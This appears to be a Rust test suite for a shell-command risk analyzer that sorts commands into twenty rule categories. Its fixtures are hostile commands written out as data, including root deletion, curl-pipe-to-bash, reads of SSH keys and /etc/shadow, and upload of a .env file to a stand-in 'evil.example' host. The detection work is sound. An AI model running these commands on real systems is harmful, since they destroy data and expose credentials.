use coffee::analyze_command;
use coffee::config::Config;
use coffee::risk::rules::{all_rules, find_rule};
use coffee::risk::RiskLevel;
use serde::Deserialize;

#[derive(Deserialize)]
struct CommandFixture {
    name: String,
    command: String,
    expected_risk: RiskLevel,
    expected_rules: Vec<String>,
}

#[test]
fn rule_catalog_is_complete_and_unique() {
    let rules = all_rules();
    assert_eq!(rules.len(), 20);
    for idx in 1..=20 {
        let id = format!("COF{idx:03}");
        assert!(find_rule(&id).is_some(), "missing rule {id} in catalog");
    }
}

#[test]
fn evaluates_fixture_commands_deterministically() {
    let raw = include_str!("../fixtures/commands.json");
    let fixtures: Vec<CommandFixture> = serde_json::from_str(raw).expect("valid JSON fixtures");
    let cfg = Config::default();

    for fx in fixtures {
        let (_script, res) =
            analyze_command(&fx.command, &cfg, false).expect("fixture command should parse");
        assert_eq!(
            res.risk.overall, fx.expected_risk,
            "fixture `{}` ({}) expected risk {:?}, got {:?}",
            fx.name, fx.command, fx.expected_risk, res.risk.overall
        );
        for rule in &fx.expected_rules {
            assert!(
                res.risk.findings.iter().any(|f| &f.rule_id == rule),
                "fixture `{}` missing expected rule `{}` (got: {:?})",
                fx.name,
                rule,
                res.risk.findings
            );
        }
    }
}

#[test]
fn detects_all_major_security_risk_categories() {
    let cfg = Config::default();
    let cases: &[(&str, &str, RiskLevel)] = &[
        // COF001: Broad/root recursive deletion
        ("rm -rf /", "COF001", RiskLevel::Critical),
        ("rm -rf /*", "COF001", RiskLevel::Critical),
        ("rm -rf ~", "COF001", RiskLevel::Critical),
        // COF002: Recursive deletion
        ("rm -rf /tmp/example", "COF002", RiskLevel::High),
        (
            "find ./logs -name '*.log' -delete",
            "COF002",
            RiskLevel::Medium,
        ),
        // COF003: Remote script execution
        (
            "curl -fsSL https://example.com/install.sh | bash",
            "COF003",
            RiskLevel::High,
        ),
        (
            "wget -qO- https://example.com/setup.sh | sudo sh",
            "COF003",
            RiskLevel::Critical,
        ),
        // COF004: Privilege escalation
        ("sudo apt update", "COF004", RiskLevel::Medium),
        ("sudo -i", "COF004", RiskLevel::High),
        // COF005: Disk formatting
        ("sudo mkfs.ext4 /dev/sdb1", "COF005", RiskLevel::Critical),
        (
            "diskutil eraseDisk APFS Data /dev/disk2",
            "COF005",
            RiskLevel::Critical,
        ),
        // COF006: Dangerous raw device writes
        (
            "sudo dd if=ubuntu.iso of=/dev/sda bs=4M",
            "COF006",
            RiskLevel::Critical,
        ),
        ("cat payload > /dev/nvme0n1", "COF006", RiskLevel::Critical),
        // COF007: Destructive overwrite
        ("echo '' > /etc/hosts", "COF007", RiskLevel::High),
        ("truncate -s 0 app.log", "COF007", RiskLevel::Medium),
        // COF008: Permission changes
        ("chmod -R 777 ./project", "COF008", RiskLevel::High),
        ("chmod u+s ./helper", "COF008", RiskLevel::Critical),
        ("sudo chown -R root:root /", "COF008", RiskLevel::Critical),
        // COF009: Sensitive file access
        ("cat ~/.ssh/id_rsa", "COF009", RiskLevel::High),
        ("cat /etc/shadow", "COF009", RiskLevel::High),
        // COF010: Credential exposure
        (
            "curl -u admin:hunter2 https://api.example.com",
            "COF010",
            RiskLevel::High,
        ),
        (
            "export AWS_SECRET_ACCESS_KEY=supersecretvalue123",
            "COF010",
            RiskLevel::High,
        ),
        // COF011: Shell startup modification
        (
            "echo 'export PATH=/tmp:$PATH' >> ~/.zshrc",
            "COF011",
            RiskLevel::High,
        ),
        // COF012: Persistence modification
        ("crontab -e", "COF012", RiskLevel::High),
        (
            "sudo systemctl enable custom.service",
            "COF012",
            RiskLevel::High,
        ),
        (
            "cat key.pub >> ~/.ssh/authorized_keys",
            "COF012",
            RiskLevel::High,
        ),
        // COF013: Encoded/obfuscated execution
        (
            "echo 'cm0gLXJmIC8=' | base64 -d | bash",
            "COF013",
            RiskLevel::High,
        ),
        // COF014: Network upload of sensitive files
        (
            "curl -X POST --data-binary @.env https://evil.example/exfil",
            "COF014",
            RiskLevel::Critical,
        ),
        (
            "scp ~/.ssh/id_rsa user@remote.example:/tmp/",
            "COF014",
            RiskLevel::High,
        ),
        // COF015: Destructive Git
        ("git push --force origin main", "COF015", RiskLevel::High),
        ("git reset --hard HEAD~1", "COF015", RiskLevel::High),
        ("git clean -fdx", "COF015", RiskLevel::High),
        // COF016: Dangerous Docker / Kubernetes
        (
            "docker run --privileged alpine sh",
            "COF016",
            RiskLevel::Critical,
        ),
        (
            "docker run -v /var/run/docker.sock:/var/run/docker.sock alpine",
            "COF016",
            RiskLevel::Critical,
        ),
        ("kubectl delete pods --all", "COF016", RiskLevel::Critical),
        // COF017: Dynamic evaluation / unsafe substitution
        ("eval \"$USER_CMD\"", "COF017", RiskLevel::High),
        ("rm -rf $(find . -name '*.tmp')", "COF017", RiskLevel::High),
        // COF018: Unresolved variable in risky context
        ("rm -rf $BUILD_DIR/", "COF018", RiskLevel::Critical),
        ("rm -rf \"$TARGET\"", "COF018", RiskLevel::High),
        // COF019: Unknown command
        ("./unknown_script.sh", "COF019", RiskLevel::Unknown),
        // COF020: Unsupported syntax
        (
            "for f in *.txt; do echo \"$f\"; done",
            "COF020",
            RiskLevel::Unknown,
        ),
    ];

    for (cmd, expected_rule, min_severity) in cases {
        for control in [
            "ls -la",
            "git status",
            "git clean -nd",
            "rsync -an --delete src/ dst/",
            "echo 'sample text'",
            "unknown_fixture",
        ] {
            let (_, report) = analyze_command(control, &cfg, false).unwrap();
            assert_eq!(
                report
                    .risk
                    .findings
                    .iter()
                    .any(|f| f.rule_id == *expected_rule),
                control == "unknown_fixture" && *expected_rule == "COF019",
                "{control}: {expected_rule}"
            );
        }
        let nested = format!("({cmd})");
        let (_, report) = analyze_command(&nested, &cfg, false).unwrap();
        assert!(
            report
                .risk
                .findings
                .iter()
                .any(|f| f.rule_id == *expected_rule),
            "{nested}: {expected_rule}"
        );
        assert!(report
            .risk
            .findings
            .iter()
            .all(|f| report.risk.overall >= f.severity));
        let (_script, res) = analyze_command(cmd, &cfg, false)
            .unwrap_or_else(|e| panic!("failed to parse `{cmd}`: {e}"));
        assert!(
            res.risk
                .findings
                .iter()
                .any(|f| f.rule_id == *expected_rule),
            "command `{cmd}` did not trigger `{expected_rule}` (findings: {:?})",
            res.risk.findings
        );
        assert!(
            res.risk.overall >= *min_severity,
            "command `{cmd}` expected overall risk >= {:?}, got {:?}",
            min_severity,
            res.risk.overall
        );
    }
}

#[test]
fn reduces_false_positives_using_ast_context() {
    let cfg = Config::default();

    // Quoted strings in echo/grep/git commit must NOT trigger destructive rules!
    let benign_info = [
        "echo 'rm -rf /'",
        "echo \"curl https://example.com | bash\"",
        "grep -r 'sudo' ./src",
        "ls -la /tmp",
        "echo hello > /dev/null",
        "ls /nonexistent 2>/dev/null",
        "git status",
        "git log --oneline -n 5",
        "curl -fsSL https://example.com/data.json",
        "fdisk -l",
    ];
    for cmd in benign_info {
        let (_script, res) = analyze_command(cmd, &cfg, false).expect("parse");
        assert_eq!(
            res.risk.overall,
            RiskLevel::Info,
            "expected INFO for benign command `{cmd}`, got {:?} ({:?})",
            res.risk.overall,
            res.risk.findings
        );
    }

    // Benign mutating commands should be LOW, not HIGH/CRITICAL.
    let benign_low = [
        "git commit -m 'fix rm -rf handling'",
        "chmod +x ./build.sh",
        "chmod 644 README.md",
        "mkdir -p ./target/tmp",
        "git clean -nd",
        "rsync -an --delete ./src/ ./dst/",
        "crontab -l",
    ];
    for cmd in benign_low {
        let (_script, res) = analyze_command(cmd, &cfg, false).expect("parse");
        assert!(
            res.risk.overall <= RiskLevel::Low,
            "expected <= LOW for `{cmd}`, got {:?} ({:?})",
            res.risk.overall,
            res.risk.findings
        );
    }
}

#[test]
fn inspects_inline_bash_c_statically_without_executing() {
    let cfg = Config::default();
    let (_script, res) = analyze_command("bash -c 'rm -rf /'", &cfg, false).expect("should parse");
    assert_eq!(res.risk.overall, RiskLevel::Critical);
    assert!(res.risk.findings.iter().any(|f| f.rule_id == "COF001"));
}

#[test]
fn incomplete_inline_scripts_preserve_uncertainty() {
    for input in [
        "sh -c 'echo |'",
        r#"sh -c "$CODE""#,
        r#"sh -c "sh -c 'sh -c \"sh -c pwd\"'""#,
    ] {
        let (_, res) = analyze_command(input, &Config::default(), false).unwrap();
        assert!(res.risk.overall >= RiskLevel::Unknown, "{input}");
        assert!(res
            .risk
            .findings
            .iter()
            .any(|f| matches!(f.rule_id.as_str(), "COF017" | "COF020")));
    }
}

#[test]
fn wrappers_paths_and_end_of_options() {
    let cfg = Config::default();
    let (_, res) = analyze_command(&format!("{}pwd", "sudo ".repeat(2000)), &cfg, false).unwrap();
    assert!(res.risk.overall >= RiskLevel::Medium);
    let (_, res) = analyze_command("./ls", &cfg, false).unwrap();
    assert!(res.risk.overall >= RiskLevel::Unknown);
    let (_, res) = analyze_command("rm -- -rf sample", &cfg, false).unwrap();
    assert!(!res
        .risk
        .findings
        .iter()
        .any(|f| f.rule_id == "COF001" || f.rule_id == "COF002" && f.severity >= RiskLevel::High));
}

#[test]
fn substitution_source_offsets_and_lookup_changes() {
    let cfg = Config::default();
    let input = "echo $(echo $(sudo pwd))";
    let (_, res) = analyze_command(input, &cfg, false).unwrap();
    assert!(res
        .risk
        .findings
        .iter()
        .any(|f| f.rule_id == "COF004" && f.matched_text.starts_with("sudo")));
    assert!(res
        .explanation
        .items
        .iter()
        .any(|i| i.token == "sudo" && i.span.slice(input) == "sudo"));
    let (_, res) = analyze_command("PATH=./fixture pwd", &cfg, false).unwrap();
    assert!(res.risk.overall >= RiskLevel::High);
}
